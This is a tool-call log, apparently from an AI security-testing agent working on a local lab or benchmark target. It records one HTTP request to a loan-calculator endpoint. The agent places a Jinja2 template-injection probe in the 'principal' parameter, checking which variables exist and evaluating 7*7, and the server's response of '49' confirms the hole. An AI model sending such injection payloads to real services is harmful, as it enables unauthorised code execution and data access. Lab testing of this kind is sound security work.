# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-25
- **Identifier**: batch3_var_defined_and_args_du
- **Call ID**: 3JDfESsretsVjBEYHXZpHhLy80f

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: "no"
method: GET
query-params: principal={%if users is defined%}{%print(1)%}{%endif%}{%if loans is defined%}{%print(2)%}{%endif%}{%if database is defined%}{%print(3)%}{%endif%}{%if total is defined%}{%print(4)%}{%endif%}{%if amount is defined%}{%print(5)%}{%endif%}{%if calc is defined%}{%print(6)%}{%endif%}{%if output is defined%}{%print(7)%}{%endif%}{%if value is defined%}{%print(8)%}{%endif%}{%if token is defined%}{%print(9)%}{%endif%}{%print(7*7)%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (974 bytes):
GET /total_loan_payments?principal=%7B%25if+users+is+defined%25%7D%7B%25print%281%29%25%7D%7B%25endif%25%7D%7B%25if+loans+is+defined%25%7D%7B%25print%282%29%25%7D%7B%25endif%25%7D%7B%25if+database+is+defined%25%7D%7B%25print%283%29%25%7D%7B%25endif%25%7D%7B%25if+total+is+defined%25%7D%7B%25print%284%29%25%7D%7B%25endif%25%7D%7B%25if+amount+is+defined%25%7D%7B%25print%285%29%25%7D%7B%25endif%25%7D%7B%25if+calc+is+defined%25%7D%7B%25print%286%29%25%7D%7B%25endif%25%7D%7B%25if+output+is+defined%25%7D%7B%25print%287%29%25%7D%7B%25endif%25%7D%7B%25if+value+is+defined%25%7D%7B%25print%288%29%25%7D%7B%25endif%25%7D%7B%25if+token+is+defined%25%7D%7B%25print%289%29%25%7D%7B%25endif%25%7D%7B%25print%287%2A7%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 120ns, connect: 295.623µs, server: 18.059789ms, total: 19.573449ms
[info] response: HTTP/1.1 200 OK (body size: 133)
[info] response packet [size:376] saved to /home/djx/yakit-projects/temp/http-response-1979972727.txt
[info] response packet (376 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 08:07:27 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 133


        { "loan_principal": "49" ,"monthly_payment": "212.47", "loan_term_amount": "60", "total_loan_payments": "12748.2" }
        
``````````

## STDERR

(empty)
